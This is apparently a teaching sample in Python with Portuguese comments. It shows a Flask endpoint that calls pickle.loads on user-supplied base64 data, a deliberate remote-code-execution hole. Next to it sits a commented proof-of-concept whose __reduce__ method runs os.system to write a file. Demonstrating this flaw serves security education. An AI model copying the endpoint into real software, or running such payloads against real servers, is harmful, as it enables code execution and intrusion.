# insecure_deserialization.py
import pickle
import base64
from flask import Flask, request, jsonify

app = Flask(__name__)

# --- Script do Atacante (para gerar o payload) ---
# import pickle
# import os
# class RCE:
#     def __reduce__(self):
#         cmd = ('echo "Vulnerabilidade Explorada" > /tmp/pwned.txt',)
#         return (os.system, cmd)
#
# pkl = pickle.dumps(RCE())
# print(base64.b64encode(pkl))
# Payload gerado: b'gASVGQAAAAAAAACMBHN5c3RlbZJOCgAAAAAAAEVjaG8gIlZ1bG5lcmFiaWxpZGFkZSBFeHBsb3JhZGEiID4gL3RtcC9wd25lZC50eHSUjLRFLg=='
# --------------------------------------------------


@app.route('/preferencias/carregar', methods=['POST'])
def carregar_prefs():
    """
    ENDPOINT VULNERÁVEL:
    O app espera que o usuário envie suas preferências (serializadas
    com pickle e codificadas em base64) em um cookie ou JSON.
    
    O atacante envia o payload malicioso gerado acima.
    """
    dados = request.get_json()
    pref_data = dados.get('prefs_b64')

    if not pref_data:
        return jsonify({"error": "Dados não encontrados"}), 400

    try:
        # Decodifica de base64
        decoded_data = base64.b64decode(pref_data)
        
        # Vulnerabilidade: Desserialização de dados não confiáveis com pickle
        pickle.loads(decoded_data)
        
        return jsonify({"status": "Preferências carregadas"})
        
    except Exception as e:
        return jsonify({"error": f"Erro ao carregar: {str(e)}"}), 500

if __name__ == '__main__':
    app.run(debug=True, port=5007)